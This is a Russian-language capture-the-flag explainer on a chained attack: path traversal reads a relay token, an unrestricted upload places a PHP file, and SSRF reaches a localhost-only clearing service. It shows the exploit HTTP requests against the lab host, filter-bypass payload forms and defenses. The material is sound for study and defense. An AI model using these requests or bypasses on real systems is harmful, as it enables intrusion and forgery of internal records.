# Вложение: теория

<!-- EXPLANATION для «Первая кровь»: path traversal → unrestricted upload → SSRF во внутренний контур -->

## What is it

**Path traversal (CWE-22/23)** — класс багов, при котором сервер собирает путь к файлу из пользовательского ввода без закрепления "базового каталога". Приложение считает, что `/js/filemanager/uploads/` + пользовательский хвост — это всегда внутри uploads, но функции файловой системы честно разрешают `..` в любом месте пути. Защиты "в UI не показать другие папки" и "проверять только basename" не мешают traversal, потому что он живёт не в интерфейсе, а в конкатенации строк.

**Unrestricted File Upload (CWE-434)** — сервер сохраняет файл клиента и не отвечает на вопрос "что будет, если этот файл потом исполнить или отдать". Опасность определяется не самой загрузкой, а тем, где файл оказался: в каталоге, который обрабатывается PHP-интерпретатором, загруженный `.php` — это RCE. Расширение — слабый признак: настоящая проверка — "исполняется ли этот каталог веб-сервером".

**SSRF (CWE-918)** — заставить сервер сделать сетевой запрос, который выбирал бы не он. Ценность для атакующего — всё, что слушает на loopback или в приватной подсети: админ-панели, метаданные, сервисы без внешнего порта. Здесь SSRF получен не из "врезки" в приложении, а из загрузки кода: свой PHP-скрипт на хосте — идеальный SSRF-синк, которому доступны `127.0.0.1:*`.

В этой задаче три класса собраны в конвейер: traversal даёт чтение (креды), upload даёт исполнение (точка внутри контура), SSRF даёт доступ к сервису, который физически слушает только localhost.

## How it works

Условия атаки сформулируем через доверие:

1. коннектор доверяет строке `path` из query: `$_SERVER['DOCUMENT_ROOT'] . $path` → любой путь, читаемый процессом PHP;
2. конфиг доверяет константам: `$upload = true`, `$imagesonly = false`, `auth() { return true; }` → `.php` можно грузить всем;
3. внутренний сервис доверяет источнику запроса: слушает `127.0.0.1:9091` и проверяет только заголовок `X-Latis-Relay` → любой код на этом же хосте — «свой».

Уязвимые запросы (реальные, по порядку эксплуатации):

```http
GET /js/filemanager/connectors/php/filemanager.php?mode=download&path=/js/filemanager/../../../config/clearing-relay.json HTTP/1.1
Host: 89.108.127.99:8094

→ {"relay_token": "latis-ops-26-10-fa72dd90-…", "expected_header": "X-Latis-Relay", ...}
```

```http
POST /js/filemanager/connectors/php/filemanager.php HTTP/1.1
Host: 89.108.127.99:8094
Content-Type: multipart/form-data; boundary=---poc

---poc
Content-Disposition: form-data; name="mode"

add
---poc
Content-Disposition: form-data; name="currentpath"

/js/filemanager/uploads/
---poc
Content-Disposition: form-data; name="newfile"; filename="poc.php"

<?php /* POST на http://127.0.0.1:9091/v1/clearing/seal c X-Latis-Relay: <token> */ ?>
---poc
```

```http
GET /js/filemanager/uploads/poc.php HTTP/1.1
Host: 89.108.127.99:8094

→ {"code":200,"resp":"{\"result\":\"attestation_issued\",\"control_marker\":\"CTF365{...}\"}"}
```

Ключевой момент: атакующий ни на одном шаге не взаимодействует с seal напрямую. Три запроса к публичному коннектору + один к загруженному файлу — и сервер сам делает запрос во внутренний контур.

## Impact

- **RCE на публичном хосте.** Загрузка `.php` в исполняемый каталог — это произвольный код от имени PHP-процесса: чтение/запись файлов, исходящие соединения, доступ к переменным окружения. В финтех-контексте — это хост клиринговой платформы.
- **Подделка внутренних документов.** Seal-эндпоинт выпускает «итоговый акт контрольной сверки» — финансовый контрольный документ. Атакующий может выпускать аттестаты вне расчётного цикла (операция `issue_attestation` приняла произвольный `cycle_id`) — целостность сверок скомпрометирована.
- **Дальнейший pivot.** С RCE внутри хоста атакующий видит весь внутренний контур (`clearing-relay.json` упоминает `bridge_id`, другие сервисы на loopback), может сканировать `127.0.0.1` и поднимать долгоживущий доступ. Комбинируется с любым классом: traversal -> secrets, upload -> RCE -> SSRF -> internal API.

## Defenses

1. **Основная линия.**
   - Контейнмент путей: `realpath()` + `str_starts_with($target, $base)` против базового каталога; нормализация `..` на входе.
   - Upload-каталоги вне docroot; в docroot-каталогах для загрузок — отключить интерпретатор (`try_files $uri =403;` в nginx, `php_admin_flag engine off` в Apache) и раздавать файлы контроллером.
   - Внутренние API: аутентификация вызывающего (mTLS/HMAC), а не сетевое расположение; секреты — в secret manager, не в JSON рядом с кодом.

2. **Вторая линия (менее надёжна, но нужна).**
   - WAF-правила на `../` и `%2e%2e` — обходятся тривиально, поэтому только детекция, не превенция.
   - Алерты на: пути с `..` в логах коннектора, появление исполняемых файлов в upload-каталогах, запросы к seal из процессов, не имеющих права его вызывать.
   - Ротация токенов и запрет их логирования.

3. **Что включено по умолчанию в современных стеках.**
   - PHP-FPM-пулы с `open_basedir` и `security.limit_extensions` (по умолчанию только `.php`, но каталог не ограничен).
   - Фреймворки (Laravel/Symfony) не отдают пользовательские пути в файловые функции напрямую — но legacy-компоненты (CKEditor-файловые менеджеры) подключаются мимо этих слоёв.
   - Docker/сетевые политики: `internal: true`-сети закрывают вопрос «кто может дотянуться до 9091», но не «какой процесс на этом хосте».

## Why defenses break

Скелет bypass'ов этой категории:

- **Bypass 1: фильтр знает только одну форму `..`.** Урезание `../` из строки → `....//` (после вырезания снова собирается `../`), URL-encoding `%2e%2e%2f`, двойное кодирование `%252e%252e%252f`, обратный слеш на Windows `..\`. Защита должна работать на нормализованном пути, а не на сырой строке.
- **Bypass 2: `realpath()`-проверка есть, но её обходят через symlink.** Состояние гонки (TOCTOU): между `move_uploaded_file()` и проверкой атакующий меняет путь симлинком; лечится проверкой после нормализации И запретом симлинков в sandbox.
- **Bypass 3: whitelist расширений обходит исполнение.** Даже при whitelist `.png|.jpg` файл `shell.php` не пройдёт — но пройдёт `shell.phtml`, `.phar`, `.php7/.pht` при неправильной конфигурации handler'а, либо Apache с `AddHandler` ловит `shell.php.jpg`. Отсюда правило: whitelist расширений — не защита, защита — "каталог не исполняется".
- **Bypass 4: SSRF-фильтр проверяет хост, но не конечную цель.** Redirect с публичного URL на `127.0.0.1`, DNS rebinding (домен, который резолвится то в публичный IP, то в loopback), `0.0.0.0`/десятичные/IPv6-представления loopback. В этой задаче фильтра не было вовсе, но при его наличии управление curl из загруженного скрипта всё равно оставляет финальное слово за атакующим.
- **Bypass 5: заголовочная аутентификация внутреннего сервиса.** "Есть ли `X-Latis-Relay: <token>`" — проверка владения секретом без привязки к источнику. Любой код на хосте (и любой, кто прочёл JSON рядом с docroot) проходит её. Секрет, лежащий в читаемом через traversal файле, не является секретом — это главный bypass всего стенда: защита была, но хранилась на стороне, которую сама же защита не защищает.

## References

- [PortSwigger: File path traversal](https://portswigger.net/web-security/file-path-traversal)
- [PortSwigger: File upload vulnerabilities](https://portswigger.net/web-security/file-upload)
- [PortSwigger: SSRF](https://portswigger.net/web-security/ssrf)
- [OWASP File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
- [OWASP: Path Traversal](https://owasp.org/www-community/attacks/Path_Traversal)
- [OWASP: Unrestricted File Upload](https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload)
- [CWE-22](https://cwe.mitre.org/data/definitions/22.html) · [CWE-23](https://cwe.mitre.org/data/definitions/23.html) · [CWE-434](https://cwe.mitre.org/data/definitions/434.html) · [CWE-918](https://cwe.mitre.org/data/definitions/918.html) · [CWE-798](https://cwe.mitre.org/data/definitions/798.html)
